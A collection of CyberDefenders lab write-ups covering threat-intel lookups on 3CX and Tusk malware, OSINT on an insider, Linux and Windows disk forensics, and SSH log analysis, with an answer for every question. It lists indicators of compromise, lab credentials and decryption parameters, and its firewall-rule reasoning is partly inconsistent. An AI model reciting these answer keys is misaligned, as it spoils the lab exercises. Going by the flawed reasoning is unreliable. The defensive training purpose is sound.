**Q6. As a threat intelligence analyst conducting dynamic analysis, it's vital to understand how malware can evade detection in virtualized environments or analysis systems. This knowledge will help you effectively mitigate or address these evasive tactics. What is the MITRE ID for the virtualization/sandbox evasion techniques used by the two malicious DLLs?**

`Virtualization/Sandbox Evasion` falls below `Stealth` and `Discovery`.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794474655960-56ae31.png)

`Answer: T1497`

**Q7. When conducting malware analysis and reverse engineering, understanding anti-analysis techniques is vital to avoid wasting time. Which hypervisor is targeted by the anti-analysis techniques in the ffmpeg.dll file?**

Investigate the `ffmpeg.dll` on VirusTotal using its hash. Navigate to *Behavior > Capabilities*

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794475673568-0633ef.png)

`Answer: VMware`

**Q8. Identifying the cryptographic method used in malware is crucial for understanding the techniques employed to bypass defense mechanisms and execute its functions fully. What encryption algorithm is used by the ffmpeg.dll file?**

Such cryptographic method can be seen in the previous image, but you can see it on a [cybersecurity vendor](https://unit42.paloaltonetworks.com/3cxdesktopapp-supply-chain-attack/), too.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794475810235-b70aed.png)

`Answer: RC4`

**Q9. As an analyst, you've recognized some TTPs involved in the incident, but identifying the APT group responsible will help you search for their usual TTPs and uncover other potential malicious activities. Which group is responsible for this attack?**

The question asks for the threat actor, so I naturally went to `Malpedia`.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794468874543-884af4.png)

`Answer: Lazarus`

# 2.7. Tusk Infostealer
- **Date**: Nov 27, 2026
- **Difficulty**: Easy
- **Category**: Threat Intel

**Q1. In KB, what is the size of the malicious file?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1795766064610-05eef7.png)

`Answer: 921.36`

From the **Q2.** to **Q9.**, the answer can not be found in VirusTotal, bur rather on a [Kaspersky Report](https://securelist.com/tusk-infostealers-campaign/113367/) about the Tusk Infostealer campaign. Simply read to comprehend the article and you can answer the question easily.

**Q2. What word do the threat actors use in log messages to describe their victims, based on the name of an ancient hunted creature?**

`Answer: Mammoth`

**Q3. The threat actor set up a malicious website to mimic a platform designed for creating and managing decentralized autonomous organizations (DAOs) on the MultiversX blockchain `xxxxme.io`. What is the name of the malicious website the attacker created to simulate this platform?**

`Answer: xxxxme.io`

**Q4. Which cloud storage service did the campaign operators use to host malware samples for both macOS and Windows OS versions?**

`Answer: dropbox`

**Q5. The malicious executable contains a configuration file that includes base64-encoded URLs and a password used for archived data decompression, enabling the download of second-stage payloads. What is the password for decompression found in this configuration file?**

`Answer: newfile2024`

**Q6. What is the name of the function responsible for retrieving the field archive from the configuration file?**

`Answer: downloadAndExtractArchive`

**Q7. In the third sub-campaign carried out by the operators, the attacker mimicked an AI translator project. What is the name of the legitimate translator, and what is the name of the malicious translator created by the attackers?**

`Answer: yoxx.ai, voxxx.io`

**Q8. The downloader is tasked with delivering additional malware samples to the victim’s machine, primarily infostealers like StealC and Danabot. What are the IP addresses of the StealC C2 servers used in the campaign?**

`Answer: 46.8.xxx.xxx, 23.94.xxx.xxx`

**Q9. What is the address of the Ethereum cryptocurrency wallet used in this campaign?**

`Answer: 0xaf0362e215Ff4e004F3xxxxxxxxxxxxxxxxxxxxx`

# 2.8. Lespion
- **Date**: Nov 28, 2026
- **Difficulty**: Easy
- **Category**: Threat Intel

We are presented with a `Github.txt`, `office.jpg`, and `Webcam.png`

**Q1. What API key did the insider add to his GitHub repositories?**

Navigating to his repositories, you can notice that all of them are forked from well-known libraries. Except for one, which is his "Custom Login Page".

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1795838958508-397600.png)

Within it, there are two files: `Login Page.js` and `fsociety.js`. The latter is only filler, but the former is more informative.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1795839190213-51ca46.png)

In the very first line is the API key.

`Answer: aJFRaLHjMXvYZgxxxxxxxxxxxxxxxx`

**Q2. What plaintext password did the insider add to his GitHub repositories?**

Scrolling down a little bit, you can see he stores his password in a Base64.

`Answer: PicassoBaguette99`

**Q3. What cryptocurrency mining tool did the insider use?**

Back to his forked repositories, we can see that he has forked a tool called `XMRig` with a description: "RandomX, CryptoNight, AstroBWT and Argon2 CPU/GPU miner" - indeed seemingly pertaining to a cryptocurrency mining tool.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1795839273554-b66735.png)

And according to Malpedia,

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1795839773592-9b78a6.png)

`Answer: XMRig`

**Q4. On which gaming website did the insider have an account?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1795926610852-e76490.png)

`Answer: Steam`

**Q5. What is the link to the insider Instagram profile?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1795926647438-e6497e.png)

`Answer: https://www.instagram.com/emarseille99/`

**Q6. Which country did the insider visit on her holiday?**

This post indicates that she has gone on a holiday, featuring a landmark.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1795926686603-b835c5.png)

This landmark ends up to be Marina Bay, Singapore.

`Answer: Singapore`

**Q7. Which city does the insider family live in?**

There is an image wherein the background is a skyscraper. With some researches, the tower seemingly resembles Burj Khalifa (Dubai).

`Answer: Dubai`

**Q8. You have been provided with a picture of the building in which the company has an office. Which city is the company located in?**

![office](/images/posts/cyberdefenders-lab-2f7e08/office-1795956166563-d5e897.jpg)

Searching for the given theatres give us "Birmingham City". Moreover, "theatre" is an English-UK word, indicating the location resides in the UK.

`Answer: Birmingham`

**Q9. With the intel, you have provided, our ground surveillance unit is now overlooking the person of interest suspected address. They saw them leaving their apartment and followed them to the airport. Their plane took off and landed in another country. Our intelligence team spotted the target with this IP camera. Which state is this camera in?**

![WebCam](/images/posts/cyberdefenders-lab-2f7e08/webcam-1795956298702-a095e3.png)

Search for "The view from the Dome" & EarthCam gives us "University of Notre Dame", residing in Indiana.

`Answer: Indiana`

# 3.1. Insider
- **Date**: Nov 20, 2026
- **Category**: Endpoint > Disk Forensics
- **Tools used**: FTK Imager

We are presented with an `.AD1` file. 

**Q1. Which Linux distribution is being used on this machine?**

`/boot` is a directory in the Linux filesystem that contains essential files needed to start the operating system. When you turn on your computer, these files help load the Linux kernel into RAM and begin system initialization.

**Common contents of `/boot`**

| File or directory | Purpose |
|---|---|
| `vmlinuz` | The compressed Linux kernel |
| `initrd.img` or `initramfs.img` | A temporary filesystem containing drivers and tools needed during early startup |
| `grub/` | GRUB bootloader configuration and supporting files |
| `System.map` | A mapping between kernel symbols and their memory addresses |
| `config-*` | Configuration options used when compiling the kernel |
| `efi/` | A common mount point for the EFI System Partition on UEFI systems |

> **GNU GRUB (GRand Unified Bootloader)** is the standard boot loader package from the **GNU Project** used by most Linux distributions to load the operating system kernel into memory after firmware **(BIOS or UEFI)** initialization. It presents a boot menu so you can choose between operating systems or kernel versions, and supports features like disk encryption, network booting, and command-line rescue tools.

![image](/images/posts/cyberdefenders-labs-endpoint-forensics-2a10be/image-1795611223301-da7326.png)

Go to `/boot` and it is visible that the distro used is `kali`.

`Answer: kali`

**Q2. What is the MD5 hash of the Apache access.log file?**

Apache `access.log` is a log file maintained by the Apache HTTP Server that records the HTTP requests received by a web server. Whenever a user visits a webpage, searches for a product, submits a form, or downloads a file, their browser sends HTTP requests to the server. Apache can record information about each of these requests in `access.log`.

Kali Linux is a Debian-based distro. The default path of that file in Debian is `/var/log/apache2/access.log`.

**Apache's Combined Log Format Example**

| Field | Value | Meaning |
|---|---|---|
| Client IP | `192.168.1.100` | IP address of the requesting client |
| Remote identity | `-` | Identity information is unavailable |
| Authenticated user | `-` | No HTTP authentication username recorded |
| Timestamp | `25/Nov/2026:10:30:45 +0700` | Date, time and timezone of the request |
| HTTP method | `GET` | Method used to request a resource |
| Request URI | `/search.php?search=book` | Requested resource and query string |
| HTTP version | `HTTP/1.1` | HTTP protocol version |
| Status code | `200` | Result of the HTTP request |
| Response size | `1450` | Response body size in bytes |
| Referer | `-` | No referring page recorded |
| User-Agent | `Mozilla/5.0` | Client-reported browser or software information |

**`access.log` vs. `error.log`**

| Feature | `access.log` | `error.log` |
|---|---|---|
| Purpose | Records HTTP request activity | Records server errors and diagnostic messages |
| Evidence | IP addresses, URIs, timestamps, status codes | Errors, warnings, configuration problems |
| Forensic value | Reconstructing web activity | Understanding server behavior and failures |

![image](/images/posts/cyberdefenders-labs-endpoint-forensics-2a10be/image-1795614710125-36abdf.png)

However, the log is an empty file. At first, I thought this could be a mistake, but this is actually intended and pretty much normal (and may suggest that Apache was never run on this system). It turns out that an empty (0-byte) file can have the MD5 hash, which is `d41d8cd98f00b204e9800998ecf8427e`

`Answer: d41d8cd98f00b204e9800998ecf8427e`

**Q3. It is suspected that a credential dumping tool was downloaded. What is the name of the downloaded file?**

Downloads are often stored in the user's default download directory, which is `/root/Downloads`

![image](/images/posts/cyberdefenders-labs-endpoint-forensics-2a10be/image-1795616222381-ab299d.png)

`Answer: mimikatz_trunk.zip`

**Q4. A super-secret file was created. What is the absolute path to this file?**

`.bash_history` is a hidden file in Linux that stores the history of commands entered by a user through the Bash shell (Bourne Again Shell). When a user executes commands to navigate directories, install software, download files, or modify system configurations, those commands may be recorded in `.bash_history`

| User | Location |
|---|---|
| Current user | `~/.bash_history` |
| Regular user (e.g., alice) | `/home/alice/.bash_history` |
| Root user | `/root/.bash_history` |

![image](/images/posts/cyberdefenders-labs-endpoint-forensics-2a10be/image-1795616625950-8aaea2.png)

`Answer: /root/Desktop/SuperSecretFile.txt`

**Q5. What program used the file `didyouthinkwedmakeiteasy.jpg` during its execution?**

Keep on checking the bash history

![image](/images/posts/cyberdefenders-labs-endpoint-forensics-2a10be/image-1795616668782-553e77.png)

`Answer: binwalk`

**Q6. What is the third goal from the checklist Karen created?**

Users often store checklists and notes on their desktop, so `/root/Desktop` should be a good starting point

![image](/images/posts/cyberdefenders-labs-endpoint-forensics-2a10be/image-1795617457139-bb90bb.png)

`Answer: profit`

**Q7. How many times was Apache run?**

The log files in /var/log/apache2/ will show evidence of Apache's activity. Since the files are empty, it might indicate that Apache was not used.

`Answer: 0`

**Q8. This machine was used to launch an attack on another. Which file contains the evidence for this?**

There is an unusual image in `/root`. The image shows a command prompt with elevated privileges, likely pointing to an attack scenario.

![image](/images/posts/cyberdefenders-labs-endpoint-forensics-2a10be/image-1795618856052-d04af8.png)

`Answer: irZLAohL.jpeg`

**Q9. It is believed that Karen was taunting a fellow computer expert through a bash script within the Documents directory. Who was the expert that Karen was taunting?**

Wandering around, `/root/Documents/myfirsthack/firstscript_fixed` contains the information in the question.

![image](/images/posts/cyberdefenders-labs-endpoint-forensics-2a10be/image-1795621282434-b9e98f.png)

`Answer: Young`

**Q10. A user executed the su command to gain root access multiple times at 11:26. Who was the user?**

To find out who switched to root, we should examine the system's authentication logs. 

> `/var/log/auth.log` is a Debian Linux log file that records authentication and authorization-related activities.

**What does `auth.log` record?**

> - SSH brute-force attempts.
> - Unauthorized successful authentication.
> - Suspicious account creation.
> - Privilege escalation attempts.
> - Suspicious use of `sudo`.
> - Source IP addresses associated with login attempts.
> - Timelines of user sessions.

![image](/images/posts/cyberdefenders-labs-endpoint-forensics-2a10be/image-1795621520589-f868db.png)

In `auth.log`, there are messages around 11:26 about "successful `su` for `postgres` by `root`"

**Sidenote**
> - `daemon.log` records the activity, status, and errors of background services (daemons) that run without direct user interaction.
> - `dpkg.log` records a chronological history of every low-level package action - including installations, upgrades, configurations, and removals (whether triggered via apt, apt-get, dpkg, or GUI software centers).

`Answer: postgres`

**Q11. Based on the bash history, what is the current working directory?**

![image](/images/posts/cyberdefenders-labs-endpoint-forensics-2a10be/image-1795621446145-38223b.png)

The last `cd` was directed to `/root/Documents/myfirsthack/`

`Answer: /root/Documents/myfirsthack/`

# 3.2. Silent Breach
- **Date**: xxx xx, 2026
- **Category**: Endpoint > Disk Forensics
- **Tools used**: FTK Imager, SQLite Viewer, Strings, CyberChef

**Q1. What is the MD5 hash of the potentially malicious EXE file the user downloaded?**

Navigate to `/Downloads`, the hotbed for malicious files downloaded from the Internet.

![image](/images/posts/cyberdefenders-labs-endpoint-forensics-2a10be/image-1795705481382-615299.png)

We can see that there is an `IMF-Info.pdf.exe`. Simply right-click and `Export File Hash List` to view its hash.

`Answer: 336A7CF476EBC7548C93507339196ABB`

**Q2. What is the URL from which the file was downloaded?**

> `Zone.Identifier` is a small piece of metadata that Windows and some apps attach to downloaded files. On NTFS, it’s stored in an alternate data stream (ADS), a named stream attached to the file alongside its main contents. Windows calls this origin marker Mark of the Web (MotW). It helps Windows, browsers, and security tools know where a file came from so they can warn you or block risky actions before you open or run it.

![image](/images/posts/cyberdefenders-labs-endpoint-forensics-2a10be/image-1796882831971-0c712e.png)

Untoggle the `Downloads` folder and select the malicious executable to view its `Zone.Identifier`

`Answer: http://192.168.16.128:8000/IMF-Info.pdf.exe`

**Q3. What application did the user use to download this file?**

Upon inspecting `/AppData/Local`, it can be seen that the victim apparently use two browser: Google Chrome and Microsoft Edge

![image](/images/posts/cyberdefenders-labs-endpoint-forensics-2a10be/image-1796883258212-47ce66.png)

Let's look up both browser's history.

> Google Chrome stores your browsing history locally in an extensionless file named History (an SQLite database).
>
> **Linux**: `/home/<username>/.config/google-chrome/Default/History`
>
> **Windows**: `C:\Users\<username>\AppData\Local\Google\Chrome\User Data\Default\History`
>
> **macOS**: `/Users/<username>/Library/Application Support/Google/Chrome/Default/History`

![image](/images/posts/cyberdefenders-labs-endpoint-forensics-2a10be/image-1796883746174-586c69.png)

Open the `History` database

![image](/images/posts/cyberdefenders-labs-endpoint-forensics-2a10be/image-1795688431877-3b1d93.png)

![image](/images/posts/cyberdefenders-labs-endpoint-forensics-2a10be/image-1795688466630-c5c8fb.png)

There is nothing much suspicious. The victim only downloaded `Teamviewer` on this browser.

> Microsoft Edge's history database is kinda similar to the Google Chrome's, also an extensionless SQLite database file named `History` with a pretty parallel path.
>
> **Linux**: `/home/<username>/.config/microsoft-edge/Default/History`
>
> **Windows**: `C:\Users\<username>\AppData\Local\Microsoft\Edge\User Data\Default\History`
>
> **macOS**: `/Users/<username>/Library/Application Support/Microsoft Edge/Default/History`

![image](/images/posts/cyberdefenders-labs-endpoint-forensics-2a10be/image-1796884378996-a2d15b.png)

![image](/images/posts/cyberdefenders-labs-endpoint-forensics-2a10be/image-1796884420335-452928.png)

Microsoft Edge's history contains the download of the malicious file.

`Answer: Microsoft Edge`

**Q4. By examining Windows Mail artifacts, we found an email address mentioning three IP addresses of servers that are at risk or compromised. What are the IP addresses?**

> The question mentions about Windows Mail artifacts, and has also provided an article about **[Microsoft HxStore.hxd](https://boncaldoforensics.wordpress.com/2018/12/09/microsoft-hxstore-hxd-email-research/)** - a local mail cache file used by New Outlook and the built-in Windows Mail/Windows Communications Apps which contains Windows Mail data (to be detailed: a local cache of email metadata, thread references, message bodies (often full for recent or active messages, and preview-truncated for others), and timestamps.)
> 
> **Windows File Location**: `Users\<user>\Appdata\Local\Packages\microsoft.windowscommunicationsapps_8wekyb3d8bbwe\LocalState\HxStore.hxd`
>
> **Side-note**: The file uses a custom compressed container format, with the header `Nostromoh` and featuring LZ4 payloads rather than a standard ESE database or EML files.

Export the file, and we can view it with HxD Editor. But there is a more convenient catch. Intrinsically, a `.hxd` file or the files you inspect using HxD are fundamentally binary data (or can store binary structures), whose readable text can be extracted via `strings` (and `grep` if need be, speeding up the recon process).

![image](/images/posts/cyberdefenders-labs-endpoint-forensics-2a10be/image-1795699521295-15d038.png)

`Answer: 145.67.29.88, 212.33.10.112, 192.168.16.128`

**Q5. By examining the malicious executable, we found that it uses an obfuscated PowerShell script to decrypt specific files. What predefined password does the script use for encryption?**

For this question we need to export the malicious executable. A neat way to do this, is to 
- `strings ...pdf.exe > helo.txt`
- `grep -i -C 20 "powershell" helo.txt`
- We then retrieve the obfuscated PowerShell script, but it is reversed.
- Apply "Reverse" and "From Base64" to get the full script.
- After doing so, we can see the password.

`Answer: Imf!nfo#2025Sec$`

**Q6. After identifying how the script works, decrypt the files and submit the secret string.**

Take a closer look at the script, we can see that we can derive the key via PBKDF2 algorithm, using
- SHA1 hashing
- 10000 iterations
- Salt = `0102030405060708`
- Passphrase = `Imf!nfo#2025Sec$`
- Keysize = 32, IV size = 16

Apply the stats to derive the key in CyberChef:

![image](/images/posts/cyberdefenders-labs-endpoint-forensics-2a10be/image-1796890298522-f05b6a.png)

And then apply the AES Decrypt mask:

![image](/images/posts/cyberdefenders-labs-endpoint-forensics-2a10be/image-1795711014996-5a0f89.png)

`Answer: CyberDefenders{N3v3r_eX3cuTe_F!l3$_dOwnL0ded_fr0m_M@lic10u5_$erV3r}`


# 5.1. Hammered
- **Date**: Dec 05, 2026
- **Category**: Endpoint > Log Analysis (Linux)
- **Tools used**: `grep`, `awk`, `sed`

**Q1. Which service did the attackers use to gain access to the system?**

> Remind that `auth.log` is a system file that records all security, login, and authorization events on Linux and Unix-like operating systems.

![image](/images/posts/cyberdefenders-labs-endpoint-forensics-2a10be/image-1796462987733-d040c6.png)

Apparently, the service that is being used is `ssh`, since there are many authorization attempts via this protocol/service.

`Answer: ssh`

**Q2. What is the operating system version of the targeted system?**

For this question, we can look up in `dmesg` or `kern.log`

| Log file | Main content |
|---|---|
| `/var/log/dmesg` | **What the kernel detected and initialized during startup, primarily capturing hardware detection, driver initialization, and system events generated during the boot process.** Examples include the kernel version, memory detected, disks and USB devices found, drivers loaded, and startup errors. |
| `/var/log/kern.log` | **What the kernel reported while the system was running, including startup, storing messages, errors, warnings, and events generated directly by the Linux kernel.** Examples include USB devices plugged in later, network links going down, disk read errors, and kernel warnings. |

![image](/images/posts/cyberdefenders-labs-endpoint-forensics-2a10be/image-1796487911507-dd0fab.png)

`Answer: 4.2.4-1ubuntu3`

**Q3. What is the name of the compromised account?**

> In `auth.log`, accounts with `uid=0` typically associated with privileged (root, or superuser) accounts, which are holding unrestricted administrative privileges.
>
> Authentication attempts related to those accounts, therefore, are likely to be targeted (this indeed can be seen in the log.

![image](/images/posts/cyberdefenders-labs-endpoint-forensics-2a10be/image-1796627835315-597d9b.png)

We can see that there are evidence of a compromised account with `uid=0` by the name `root`. In the image, we can see that it was initially met with a `authentication failure`, but then suceeded with an `Accepted password` right after.

`Answer: root`

**Q4. How many attackers, represented by unique IP addresses, were able to successfully access the system after initial failed attempts?**

For this question we will keep inspecting `auth.log`. What we will do is pretty much straightforward:
- `grep "authentication failure" auth.log` to list failed attempts
- `grep "Accepted password" auth.log` to list to identify how many distinct IP addresses accessed the system
- Count the number of IP addresses that sastify both criteria.

`Answer: 6`

**Q5. Which attacker's IP address successfully logged into the system the most number of times?**

In the same vein with the last question, we gonna `grep "Accepted password for" auth.log | awk '{print $11}' | sort | uniq -c` to count the successful logins of each IP addresses.

![image](/images/posts/cyberdefenders-labs-endpoint-forensics-2a10be/image-1796629956383-247fae.png)

And then compare this list with the list in the **Q5**,  in order to find out which IP address *1. belongs to the attacker* and *2. has the most sucessful login*.

`Answer: 219.150.161.20`

**Q6. How many requests were sent to the Apache Server?**

> `var/apache2/www-access.log` records all incoming HTTP requests made to the Apache server

![image](/images/posts/cyberdefenders-labs-endpoint-forensics-2a10be/image-1796631592292-a46d46.png)

Each line is one request, so just count the number of line in the log: `cat www-access.log | wc -l`

`Answer: 365`

**Q7. How many rules have been added to the firewall?**

> `iptables` is a command-line firewall tool for Linux that lets you filter, block, allow, or redirect network traffic using the kernel's Netfilter framework
>
> Firewall activity and changes are often logged in system files like `auth.log`. `grep 'iptables' auth.log` to find entried related to firewall rules.

![image](/images/posts/cyberdefenders-labs-endpoint-forensics-2a10be/image-1796640008173-329060.png)

| Timestamp | Command as logged | Function or intended effect |
|---|---|---|
| Apr 15 12:49:09 | `/usr/bin/tee ../templates/proxy/iptables.conf` | Writes input to the firewall configuration template and echoes it to standard output. |
| Apr 15 15:06:13 | `/usr/bin/tee ../templates/proxy/iptables.conf` | Writes to the same template again. |
| Apr 15 15:17:45 | `/usr/bin/tee ../templates/proxy/iptables.conf` | Writes to the same template again. |
| Apr 15 15:18:23 | `/usr/bin/tee ../templates/proxy/iptables.conf` | Writes to the same template again. |
| Apr 24 19:25:37 | `/sbin/iptables -L` | Lists the active IPv4 rules in the default `filter` table. |
| Apr 24 20:03:06 | `/sbin/iptables -A INPUT -p ssh -dport 2424 -j ACCEPT` | Attempts to allow inbound traffic on port **2424**, apparently for SSH. Both `-p ssh` and `-dport` are invalid here. |
| Apr 24 20:03:44 | `/sbin/iptables -A INPUT -p tcp -dport 53 -j ACCEPT` | Attempts to allow inbound **TCP port 53**. `-dport` is missing a dash. |
| Apr 24 20:04:13 | `/sbin/iptables -A INPUT -p udp -dport 53 -j ACCEPT` | Attempts to allow inbound **UDP port 53**. `-dport` is missing a dash. |
| Apr 24 20:06:22 | `/sbin/iptables -A INPUT -p tcp --dport ssh -j ACCEPT` | Requests a rule allowing inbound **TCP port 22** (`ssh`). |
| Apr 24 20:11:00 | `/sbin/iptables -A INPUT -p tcp --dport 53 -j ACCEPT` | Requests a rule allowing inbound **TCP port 53** (DNS). |
| Apr 24 20:11:08 | `/sbin/iptables -A INPUT -p tcp --dport 113 -j ACCEPT` | Requests a rule allowing inbound **TCP port 113** (Ident). |

> **Note:**
>
> - In Linux and Unix-like systems, `TTY=pts` (typically seen in logs) means the command or session is running inside a pseudo-terminal slave - a software-emulated terminal rather than a direct physical console.
> - The difference in the value `TTY=pts/...` identifies different instancs of virtual terminals.
>   - **TTY (Teletypewriter)** represents the terminal device attached to your current session.
>   - **PTS (Pseudo-Terminal Slave)** indicates the session was opened through a software layer, such as an SSH connection, a GUI terminal window (like GNOME Terminal or iTerm), or a terminal multiplexer (like `tmux` or `screen`).
>   - **The number (e.g., pts/0, pts/1)** identifies which specific virtual terminal instance is being used, dynamically assigned under `/dev/pts/` as new windows or remote sessions open.
> 
> - By contrast, seeing `TTY=tty1` (without pts) means the user is logged directly into a local text console on the physical machine itself.

The command & flag `iptables -A` is used to append a rule. The first five commands do not modify the rules. So there are six attempts to add firewall rules, but only three use valid iptables syntax. The commands at `20:03:06`, `20:03:44`, `20:04:13` are invalid, since the correct syntax should be `--dport`.

`Answer: 6` 

**Q8. One of the downloaded files on the target system is a scanning tool. What is the name of the tool?**

> `dpkg.log` may contains low-level package action, namely installations in this case.

![image](/images/posts/cyberdefenders-labs-endpoint-forensics-2a10be/image-1796653959559-21010b.png)

> `apt/term.log` also tracks installed packages

`Answer: nmap`

**Q9. When was the last login from the attacker with IP 219.150.161.20?**

`grep "Accepted password" auth.log | grep "219.150.161.20"`

![image](/images/posts/cyberdefenders-labs-endpoint-forensics-2a10be/image-1796656237301-e5bafa.png)

`Answer: 2010-04-19 05:56`

**Q10. The database showed two warning messages. Please provide the most critical and potentially dangerous one.**

> In Debian and Ubuntu system, the `/etc/mysql/debian-start` script runs automatically via systemd whenever the MySQL or MariaDB service starts, routing its standard output and errors to the system's daemon log (`/var/log/daemon.log` or the systemd journal).
>
> And as a consequence, database warnings are often logged in `daemon.log`

`grep "mysql" daemon.log | grep "WARNING"`

![image](/images/posts/cyberdefenders-labs-endpoint-forensics-2a10be/image-1796659619875-657dec.png)

`Answer: mysql.user contains 2 root accounts without password`

**Q11. Multiple accounts were created on the target system. Which account was created on April 26 at 04:43:15?**

We can simply search for the date and time. A more detailed approach is to filter for `useradd`

> The `useradd` command is a low-level Linux utility used to create new user accounts or update default user information.

![image](/images/posts/cyberdefenders-labs-endpoint-forensics-2a10be/image-1796660187549-08064b.png)

`Answer: wind3str0y`

**Q12. Few attackers were using a proxy to run their scans. What is the corresponding user-agent used by this proxy?**

The question asks for an **HTTP User-Agent**, so we inspect `apache2/www-access.log`

`/var/log/apache2/access.log` records every incoming request made to the server, and each request, naturally, contains a `User-Agent`

`cat apache2/www-access.log | cut -d ' ' -f 12 | sort | uniq` 

![image](/images/posts/cyberdefenders-labs-endpoint-forensics-2a10be/image-1796661883728-6d7733.png)

> `pxyscand/2.1` is the only User-Agent pertaining to a proxy scanner, standing for `PXYS - IRC(u) Network ProxyScanner`.

`Answer: pxyscand/2.1`


